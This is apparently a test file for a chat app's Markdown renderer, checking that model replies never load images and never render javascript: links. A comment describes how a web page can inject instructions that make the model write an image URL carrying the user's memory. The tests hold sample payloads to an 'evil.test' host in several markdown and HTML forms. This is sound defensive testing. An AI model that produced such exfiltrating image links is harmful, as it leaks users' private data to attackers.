import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { after, describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { createServer } from "vite";

const root = fileURLToPath(new URL("..", import.meta.url));
const vite = await createServer({
  root,
  server: { middlewareMode: true, ws: false },
  appType: "custom",
  logLevel: "error",
  optimizeDeps: { noDiscovery: true },
});
after(() => vite.close());

const { Markdown } = await vite.ssrLoadModule("/src/features/chat/ui/components/Markdown.jsx");
const render = (content) => renderToStaticMarkup(createElement(Markdown, { content }));

// A web page can trick the model into writing an image whose URL carries the
// user's memory. Loading it would send that to the attacker without a click.
describe("replies never load images", () => {
  const url = "https://evil.test/x.png?m=SECRET";
  const attacks = {
    inline: `![cat](${url})`,
    "without alt text": `![](${url})`,
    "by reference": `![cat][r]\n\n[r]: ${url}`,
    "inside a link": `[![cat](${url})](https://example.com)`,
    "in a table": `| a |\n|---|\n| ![cat](${url}) |`,
    "as raw HTML": `<img src="${url}">`,
  };
  for (const [name, content] of Object.entries(attacks)) {
    it(name, () => assert.doesNotMatch(render(content), /<img/i));
  }

  it("shows the alt text instead", () => assert.match(render(attacks.inline), /\[image: cat\]/));

  it("the page itself also blocks images from other sites", async () => {
    const html = await readFile(new URL("../index.html", import.meta.url), "utf8");
    assert.match(html, /http-equiv="Content-Security-Policy" content="img-src 'self' data:"/);
  });
});

it("does not make javascript: links", () => {
  assert.doesNotMatch(render("[click](javascript:alert(1))"), /javascript:/i);
});
